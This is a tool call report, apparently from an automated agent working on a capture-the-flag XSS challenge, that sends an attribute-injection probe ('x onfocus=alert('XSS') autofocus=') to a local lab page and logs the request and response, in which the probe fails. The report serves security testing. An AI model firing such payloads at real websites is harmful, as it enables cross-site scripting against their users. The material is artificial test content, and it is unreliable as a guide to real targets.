# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_unquoted_attr_injection_
- **Call ID**: 3EL50c14DByOV3wteL9KUfiAypW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
query-params: name=x onfocus=alert('XSS') autofocus=
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (225 bytes):
GET /page?name=x+onfocus%3Dalert%28%27XSS%27%29+autofocus%3D HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 139ns, connect: 197.235µs, server: 165.008755ms, total: 166.596567ms
[info] response: HTTP/1.0 200 OK (body size: 941)
[info] request packet [size:225] saved to /home/djx/yakit-projects/temp/http-request-1761785504.txt
[info] response packet [size:1096] saved to /home/djx/yakit-projects/temp/http-response-296969296.txt
[info] response packet (1096 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:06:27 GMT
Content-Length: 941


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    x onfocus=alert('XSS') autofocus=
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     x onfocus=alert('XSS') autofocus=
                                             ^~~~           
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
